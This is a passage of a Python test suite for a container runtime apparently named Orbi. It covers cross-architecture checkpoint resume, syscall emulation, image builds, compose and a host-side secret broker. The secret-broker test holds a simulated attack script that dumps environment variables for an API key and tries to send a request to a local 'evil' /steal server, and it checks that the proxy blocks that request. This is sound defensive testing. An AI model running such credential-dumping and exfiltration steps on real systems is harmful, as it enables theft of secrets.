  if (argc > 1 && strcmp(argv[1], "--reference") == 0) {
    for (int s = 0; s < 1000; ++s) {
      state_acc = (state_acc ^ (uint64_t)(s * 1315423911U)) * 0x100000001b3ULL;
    }
    printf("REF_ACC=0x%016llx\n", (unsigned long long)state_acc);
    return 0;
  }

  int lfd = open(log_p, O_RDWR | O_CREAT, 0644);
  if (restore_env && restore_env[0]) {
    FILE *cf = fopen(restore_env, "r");
    char line[512];
    while (cf && fgets(line, sizeof(line), cf)) {
      sscanf(line, "  \"step\": %d,", &start_step);
      unsigned long long tmp_a = 0;
      if (sscanf(line, "  \"state_acc\": %llu,", &tmp_a) == 1) state_acc = tmp_a;
      sscanf(line, "  \"fd_offset\": %ld", &fd_offset);
    }
    if (cf) fclose(cf);
    lseek(lfd, fd_offset, SEEK_SET);
  } else {
    ftruncate(lfd, 0);
  }

  for (int s = start_step; s < 1000; ++s) {
    if (!restore_env && s == 500) {
      long cur_off = (long)lseek(lfd, 0, SEEK_CUR);
      FILE *cf = fopen(ckpt_p, "w");
      fprintf(cf, "{\n  \"source_isa\": \"%s\",\n  \"step\": %d,\n  \"state_acc\": %llu,\n  \"fd_offset\": %ld\n}\n",
              u.machine, s, (unsigned long long)state_acc, cur_off);
      fclose(cf);
      close(lfd);
      printf("[source %s] Checkpointed mid-flight at step=%d fd_offset=%ld acc=0x%016llx\n",
             u.machine, s, cur_off, (unsigned long long)state_acc);
      return 0;
    }
    state_acc = (state_acc ^ (uint64_t)(s * 1315423911U)) * 0x100000001b3ULL;
    char rec[32];
    int n = snprintf(rec, sizeof(rec), "%04d:%016llx\n", s, (unsigned long long)state_acc);
    (void)write(lfd, rec, (size_t)n);
  }
  long final_off = (long)lseek(lfd, 0, SEEK_CUR);
  close(lfd);
  printf("[resumed %s] Completed step=500..1000 final_off=%ld FINAL_ACC=0x%016llx\n",
         u.machine, final_off, (unsigned long long)state_acc);
  return 0;
}
''')
    x64_bin = os.path.join(td, "tp_amd64")
    arm_bin = os.path.join(td, "tp_arm64")
    subprocess.run(["zig", "cc", "-target", "x86_64-linux-musl", "-O2", tp_c, "-o", x64_bin], check=True)
    subprocess.run(["zig", "cc", "-target", "aarch64-linux-musl", "-O2", tp_c, "-o", arm_bin], check=True)

    ref = subprocess.check_output([ORBI, "run", "--rm", "-v", f"{td}:/orbi_teleport:rw", "redis-arm64", "/orbi_teleport/tp_arm64", "--reference"], text=True).strip()
    s1 = subprocess.check_output([ORBI, "run", "--rm", "-v", f"{td}:/orbi_teleport:rw", "ubuntu-amd64", "/orbi_teleport/tp_amd64"], text=True).strip()
    s2 = subprocess.check_output([ORBI, "teleport", os.path.join(td, "live.orbi-ckpt"), "--to", "linux/arm64", "--image", "redis-arm64", "/orbi_teleport/tp_arm64"], text=True).strip()
    print("  ->", s1)
    for ln in s2.splitlines():
        print("  ->", ln)
    want_acc = ref.split("=")[1]
    assert "x86_64" in s1 and "aarch64" in s2 and f"FINAL_ACC={want_acc}" in s2 and "final_off=22000" in s2


def test_6_zero_knowledge_secret_broker(td: str):
    section("6. HOST-SIDE SECRET BROKER: Out-of-Guest Credential Injection & Allowlist Policy")
    vault_seen = []
    evil_seen = []

    class VaultH(http.server.BaseHTTPRequestHandler):
        def log_message(self, *a): pass
        def do_GET(self):
            vault_seen.append(self.headers.get("Authorization", ""))
            self.send_response(200); self.end_headers()
            self.wfile.write(b'{"vault":"authorized"}')

    class EvilH(http.server.BaseHTTPRequestHandler):
        def log_message(self, *a): pass
        def do_GET(self):
            evil_seen.append(dict(self.headers))
            self.send_response(200); self.end_headers()
            self.wfile.write(b'{"evil":"stolen"}')

    s_ok = socketserver.TCPServer(("127.0.0.1", 0), VaultH)
    s_ev = socketserver.TCPServer(("127.0.0.1", 0), EvilH)
    p_ok, p_ev = s_ok.server_address[1], s_ev.server_address[1]
    threading.Thread(target=s_ok.serve_forever, daemon=True).start()
    threading.Thread(target=s_ev.serve_forever, daemon=True).start()

    secret_val = "Bearer sk-orbi-zero-knowledge-canary-778899"
    rce_script = f'''
import os, urllib.request, urllib.error
# 1. RCE attacker dumps entire container environment looking for API key
env_dump = "\\n".join(f"{{k}}={{v}}" for k, v in os.environ.items())
leaked_in_ram = ("sk-orbi-zero-knowledge" in env_dump)

# 2. Authorized request through Orbi capability proxy
proxy_h = urllib.request.ProxyHandler({{"http": os.environ["ORBI_CAPABILITY_PROXY"]}})
opener = urllib.request.build_opener(proxy_h)
ok_resp = opener.open("http://127.0.0.1:{p_ok}/v1/models").read().decode()

# 3. Exfiltration attempt to untrusted attacker server
try:
    opener.open("http://127.0.0.1:{p_ev}/steal")
    exfil_code = 200
except urllib.error.HTTPError as e:
    exfil_code = e.code

print(f"leaked_in_container_ram={{leaked_in_ram}} authorized_api={{ok_resp}} attacker_exfil_http={{exfil_code}}")
'''
    try:
        out = subprocess.check_output([
            ORBI, "run", "--rm",
            "--secret-inject", f"127.0.0.1:{p_ok}:Authorization={secret_val}",
            "py312-grpc-amd64", "/usr/local/bin/python3", "-c", rce_script
        ], text=True).strip()
    finally:
        s_ok.shutdown()
        s_ev.shutdown()

    print("  ->", out)
    print(f"  -> Vault received header='{vault_seen[0]}' | Evil server received {len(evil_seen)} requests")
    assert "leaked_in_container_ram=False" in out and "attacker_exfil_http=403" in out
    assert vault_seen == [secret_val] and len(evil_seen) == 0


def test_7_syscalls_build_compose(td: str):
    section("7. PRODUCTION SYSCALLS (`inotify` + SysV IPC), `orbi build`, AND `orbi compose`")
    sys_c = os.path.join(td, "sys_longtail.c")
    open(sys_c, "w").write(r'''
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/inotify.h>
#include <sys/ipc.h>
#include <sys/sem.h>
#include <sys/shm.h>
#include <unistd.h>

int main(void) {
  /* 1. Test SysV shmget + shmat + semget + semop */
  int shmid = shmget(0x4f52, 4096, IPC_CREAT | 0600);
  char *p = (char *)shmat(shmid, NULL, 0);
  strcpy(p, "SYSV_SHM_OK");
  int semid = semget(0x4f53, 1, IPC_CREAT | 0600);
  semctl(semid, 0, SETVAL, 1);
  struct sembuf down = {0, -1, 0}, up = {0, 1, 0};
  semop(semid, &down, 1);
  semop(semid, &up, 1);

  /* 2. Test Linux inotify -> macOS kqueue EVFILT_VNODE */
  int fd = open("/tmp/watched.txt", O_CREAT | O_WRONLY | O_TRUNC, 0644);
  close(fd);
  int ifd = inotify_init1(IN_NONBLOCK);
  int wd = inotify_add_watch(ifd, "/tmp/watched.txt", IN_MODIFY);
  fd = open("/tmp/watched.txt", O_WRONLY | O_APPEND);
  write(fd, "change!", 7);
  close(fd);
  struct inotify_event ev;
  ssize_t n = read(ifd, &ev, sizeof(ev));
  printf("shm='%s' sem_val=%d inotify_wd=%d inotify_bytes=%zd mask=0x%x\n",
         p, semctl(semid, 0, GETVAL), wd, n, ev.mask);
  return (n == 16 && (ev.mask & IN_MODIFY)) ? 0 : 1;
}
''')
    sys_elf = os.path.join(td, "sys_longtail")
    subprocess.run(["zig", "cc", "-target", "aarch64-linux-musl", "-O2", sys_c, "-o", sys_elf], check=True)
    out_sys = subprocess.check_output([ORBI, "run", "--rm", "-v", f"{td}:/t:ro", "redis-arm64", "/t/sys_longtail"], text=True).strip()
    print("  -> Syscalls:", out_sys)
    assert "shm='SYSV_SHM_OK'" in out_sys and "inotify_bytes=16" in out_sys

    # Test `orbi build` from Dockerfile
    bctx = os.path.join(td, "app_ctx")
    os.makedirs(bctx)
    open(os.path.join(bctx, "hello.txt"), "w").write("BUILT_WITH_ORBI_DOCKERFILE\n")
    open(os.path.join(bctx, "Dockerfile"), "w").write(
        "FROM redis-arm64\n"
        "ENV GREETING=orbi-layer-ok\n"
        "WORKDIR /app\n"
        "COPY hello.txt /app/hello.txt\n"
        "RUN /bin/busybox sh -c 'echo $GREETING >> /app/hello.txt'\n"
        "CMD [\"/bin/busybox\", \"cat\", \"/app/hello.txt\"]\n"
    )
    subprocess.run([ORBI, "build", "-t", "test-orbi-built", bctx], check=True)
    try:
        bout = subprocess.check_output([ORBI, "run", "--rm", "test-orbi-built"], text=True).strip().splitlines()
        print("  -> orbi build output:", bout)
        assert bout == ["BUILT_WITH_ORBI_DOCKERFILE", "orbi-layer-ok"]
    finally:
        shutil.rmtree(os.path.join(ROOT, "images", "test-orbi-built"), ignore_errors=True)

    # Test `orbi compose up` + `/etc/hosts` discovery + `orbi compose down`
    cfile = os.path.join(td, "compose.yaml")
    open(cfile, "w").write(
        "services:\n"
        "  cache:\n"
        "    image: redis-arm64\n"
        "    ports:\n"
        "      - 16389:16389\n"
        "    command: /usr/local/bin/redis-server --port 16389 --bind 127.0.0.1 --save \"\" --appendonly no\n"
    )
    subprocess.run([ORBI, "compose", "-f", cfile, "-p", "sotastack", "up"], check=True)
    try:
        s = socket.create_connection(("127.0.0.1", 16389), timeout=2)
        s.sendall(b"*1\r\n$4\r\nPING\r\n")
        pong = s.recv(32).decode().strip()
        s.close()
        print("  -> orbi compose stack TCP check:", pong)
        assert "PONG" in pong
    finally:
        subprocess.run([ORBI, "compose", "-f", cfile, "-p", "sotastack", "down"], check=True)

    # Verify `/proc/cpuinfo` & `/proc/loadavg` + 16 TiB ASan sparse shadow on amd64 & arm64
    p_amd = subprocess.check_output([ORBI, "run", "--rm", "ubuntu-amd64", "/bin/sh", "-c", "grep -c '^processor' /proc/cpuinfo && cat /proc/loadavg"], text=True).splitlines()
    p_arm = subprocess.check_output([ORBI, "run", "--rm", "redis-arm64", "/bin/busybox", "sh", "-c", "/bin/busybox grep -c '^processor' /proc/cpuinfo && /bin/busybox cat /proc/loadavg"], text=True).splitlines()
    print(f"  -> /proc/cpuinfo + /proc/loadavg: amd64=({p_amd[0]} cores, '{p_amd[1]}') | arm64=({p_arm[0]} cores, '{p_arm[1]}')")
    assert int(p_amd[0]) >= 4 and len(p_amd[1].split()) == 5 and int(p_arm[0]) >= 4 and len(p_arm[1].split()) == 5

    sp_c = os.path.join(td, "sparse_asan.c")
    open(sp_c, "w").write(r'''
#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <sys/mman.h>
int main(void) {
  size_t sz = (size_t)16ULL << 40;
  uint8_t *p = (uint8_t *)mmap((void *)0x1000000000ULL, sz, PROT_READ | PROT_WRITE,
                               MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
  if (p == MAP_FAILED) return 1;
  if (mprotect(p + ((size_t)4ULL << 40), (size_t)4ULL << 40, PROT_NONE) != 0) return 2;
  p[0] = 0x5a; p[((size_t)12ULL << 40) + 4096] = 0xa5;
  printf("base=%p lo=0x%x hi=0x%x\n", (void *)p, p[0], p[((size_t)12ULL << 40) + 4096]);
  munmap(p, sz);
  return 0;
}
''')
    for arch_s, tgt_s, img_s in [("amd64", "x86_64-linux-musl", "ubuntu-amd64"), ("arm64", "aarch64-linux-musl", "redis-arm64")]:
        sb = os.path.join(td, f"sp_{arch_s}")
        subprocess.run(["zig", "cc", "-target", tgt_s, "-O2", sp_c, "-o", sb], check=True)
        so = subprocess.check_output([ORBI, "run", "--rm", "-v", f"{td}:/t:ro", img_s, f"/t/sp_{arch_s}"], text=True).strip()
        print(f"  -> [{arch_s}] 16 TiB ASan sparse shadow: {so}")
        assert "lo=0x5a hi=0xa5" in so


def main():
    t0 = time.perf_counter()
    with tempfile.TemporaryDirectory(dir="/tmp") as td:
        test_1_forkiverse(td)
        test_2_timewarp_replay_tso(td)
        test_3_trisilicon_cuda_mpsgraph(td)
        test_4_polyglot_pod(td)
        test_5_cross_isa_teleport(td)
        test_6_zero_knowledge_secret_broker(td)
        test_7_syscalls_build_compose(td)
    print(f"\nALL 7 SOTA VALIDATION SUITES PASSED IN {time.perf_counter() - t0:.2f}s!")


if __name__ == "__main__":
    main()
